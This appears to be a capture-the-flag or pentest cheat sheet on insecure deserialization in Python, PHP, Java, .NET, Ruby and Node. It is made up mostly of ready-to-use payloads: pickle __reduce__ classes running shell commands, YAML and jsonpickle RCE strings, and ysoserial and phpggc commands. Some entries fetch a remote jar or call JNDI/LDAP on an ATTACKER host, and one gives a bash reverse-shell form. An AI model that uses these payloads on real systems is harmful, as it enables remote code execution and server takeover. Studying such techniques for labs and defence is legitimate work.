---
title: Insecure deserialization (Python pickle/yaml, PHP, Java, .NET, Ruby, Node)
category: web
tags: [deserialization, pickle, __reduce__, pickle.loads, yaml.load, pyyaml, unsafe_load, jsonpickle, marshal, php unserialize, java serialization, rO0AB, aced0005, ysoserial, .net viewstate, ysoserial.net, ruby marshal, node-serialize, base64 cookie, flask session pickle, redis cache]
sources: [https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Insecure%20Deserialization, https://book.hacktricks.wiki/en/pentesting-web/deserialization/index.html, https://docs.python.org/3/library/pickle.html, https://github.com/frohoff/ysoserial, https://github.com/pwntester/ysoserial.net, https://github.com/ambionics/phpggc]
---
# Insecure deserialization (Python pickle/yaml, PHP, Java, .NET, Ruby, Node)

## Identify the serialization format from the blob
**When you see:** Opaque base64 cookies/params/hidden fields, "remember me" tokens, uploaded "save files", cache entries.
**Try:** Decode and look at magic bytes.
```text
Python pickle : base64 starts gASV (protocol 4: 80 04 95) or gAN (protocol 3: 80 03), raw ends with '.' ; contains 'cbuiltins' / 'c__main__'
PHP serialize : O:4:"User":2:{s:4:"name";...}  a:2:{...}  base64 'Tzo' = 'O:'
Java          : hex ac ed 00 05 ; base64 rO0AB ; gzip+base64 H4sIA
.NET          : ViewState /wEP... ; BinaryFormatter AAEAAAD///// ; JSON with "$type"
Ruby Marshal  : 04 08 ; base64 BAh
Node          : JSON with _$$ND_FUNC$$_ (node-serialize)
YAML          : !!python/object/apply:  ; !ruby/object
jsonpickle    : {"py/object": "...", "py/reduce": [...]}
```
**Pitfalls:** Flask's default session is JSON-signed, not pickle; but custom sessions (Flask-Session with Redis/filesystem, Django PickleSerializer, Beaker) pickle data server-side.
**Sources:** https://book.hacktricks.wiki/en/pentesting-web/deserialization/index.html

## Python pickle RCE (__reduce__)
**When you see:** `pickle.loads`, `pickle.load`, `_pickle`, `cPickle`, `dill`, `joblib.load`, `torch.load` (weights_only=False), `pandas.read_pickle` on user data.
**Try:** Build an object whose `__reduce__` returns a callable + args.
```python
import pickle, base64, os
class P:
    def __reduce__(self):
        return (os.system, ("cat /flag* > /app/static/f.txt",))
print(base64.b64encode(pickle.dumps(P())).decode())

# return output instead of exit code when the result object is displayed:
class Q:
    def __reduce__(self):
        import subprocess
        return (subprocess.check_output, (["sh","-c","cat /flag*"],))
# eval variant (any expression):
class R:
    def __reduce__(self): return (eval, ("__import__('os').popen('id').read()",))
```
**Pitfalls:** Build the payload with the same Python major version (protocol). If `find_class` is restricted (RestrictedUnpickler allowing only some modules), look for allowed modules that expose dangerous attributes (e.g. `builtins.getattr` chains) or use pickle opcodes manually (`pickletools`, `pker` tool). `os.system` output goes to server stdout, not the response.
**Sources:** https://docs.python.org/3/library/pickle.html, https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Deserialization/Python.md

## Python YAML / jsonpickle deserialization
**When you see:** `yaml.load(data)` without SafeLoader, `yaml.unsafe_load`, `yaml.load(data, Loader=yaml.Loader / FullLoader(old))`, `jsonpickle.decode`.
**Try:**
```yaml
!!python/object/apply:os.system ["cat /flag* > /tmp/f"]
!!python/object/apply:subprocess.check_output [["cat", "/flag.txt"]]
!!python/object/new:subprocess.check_output [["id"]]
# FullLoader bypass (PyYAML < 5.4)
!!python/object/new:tuple [!!python/object/new:map [!!python/name:eval , ["__import__('os').system('id')"]]]
```
```json
{"py/object": "__main__.x", "py/reduce": [{"py/function": "os.system"}, ["id"]]}
{"py/reduce": [{"py/type": "subprocess.check_output"}, {"py/tuple": [["cat","/flag.txt"]]}]}
```
**Pitfalls:** `yaml.safe_load` is safe. PyYAML >= 5.4 FullLoader blocks `python/object/apply`.
**Sources:** https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Deserialization/YAML.md

## PHP unserialize and phar (summary)
**When you see:** `O:` serialized strings, `unserialize(` in source.
**Try:** Modify properties or chain magic methods; phpggc for framework gadgets. Full details in php-tricks.md.
```bash
./phpggc -l laravel ; ./phpggc Laravel/RCE9 system id -b
php -r 'class A{public $cmd="cat /flag";} echo serialize(new A);'
```
**Pitfalls:** Private/protected property names contain null bytes - always URL/base64 encode.
**Sources:** https://github.com/ambionics/phpggc

## Java deserialization (ysoserial)
**When you see:** `rO0AB`/`aced0005`, Java app (JSESSIONID, Spring, Tomcat), `ObjectInputStream.readObject`, JMX/RMI, Apache Commons Collections in the classpath.
**Try:**
```bash
java -jar ysoserial-all.jar CommonsCollections5 'touch /tmp/pwn' | base64 -w0
java -jar ysoserial-all.jar URLDNS 'http://x.ATTACKER-DNS' | base64 -w0     # safe detection, no gadget needed
# Java 16+ needs --add-opens flags when running ysoserial:
java --add-opens=java.xml/com.sun.org.apache.xalan.internal.xsltc.trax=ALL-UNNAMED --add-opens=java.base/java.net=ALL-UNNAMED -jar ysoserial-all.jar CommonsCollections6 'id'
```
**Pitfalls:** `Runtime.exec` does not interpret shell syntax - use `bash -c {echo,BASE64}|{base64,-d}|{bash,-i}` form. Pick a gadget matching libraries present (check `pom.xml`/jar list).
**Sources:** https://github.com/frohoff/ysoserial

## Java/Jackson/fastjson/SnakeYAML polymorphic JSON/YAML
**When you see:** JSON with `@type` (fastjson), `["com.foo.Class", {...}]` (Jackson default typing), SnakeYAML `new Yaml().load()` (< 2.0).
**Try:**
```yaml
!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://ATTACKER/yaml-payload.jar"]]]]
```
```json
{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://ATTACKER:1389/Exploit","autoCommit":true}
```
**Pitfalls:** JNDI/LDAP gadgets need egress and modern JDKs block remote codebase loading; local gadgets differ by version.
**Sources:** https://book.hacktricks.wiki/en/pentesting-web/deserialization/index.html

## .NET (ViewState, BinaryFormatter, Json.NET TypeNameHandling)
**When you see:** ASP.NET `__VIEWSTATE` without MAC, leaked `machineKey` in `web.config`, JSON with `"$type"`.
**Try:**
```bash
ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "cmd /c whoami" --validationalg="SHA1" --validationkey="<KEY>" --generator=<__VIEWSTATEGENERATOR> 
ysoserial.exe -f Json.Net -g ObjectDataProvider -o raw -c "calc"
```
**Pitfalls:** Needs Windows/Mono to run ysoserial.net. ViewState MAC disabled is rare in modern .NET.
**Sources:** https://github.com/pwntester/ysoserial.net

## Ruby Marshal / YAML and Node node-serialize
**When you see:** Rails cookies (`BAh` base64), `Marshal.load`, `YAML.load` (Psych < 4), Node `node-serialize`.
**Try:**
```text
Ruby: universal gadget chains for Ruby 2.x-3.x (e.g. "Universal Deserialisation Gadget for Ruby 2.x-3.x" by vakzz / elttam) -> search exact Ruby version
Node: {"x":"_$$ND_FUNC$$_function(){require('child_process').execSync('id')}()"}   (see node-prototype-pollution.md)
```
**Pitfalls:** Ruby gadget chains change with Ruby and gem versions; build payload with the same version (Docker).
**Sources:** https://book.hacktricks.wiki/en/pentesting-web/deserialization/index.html
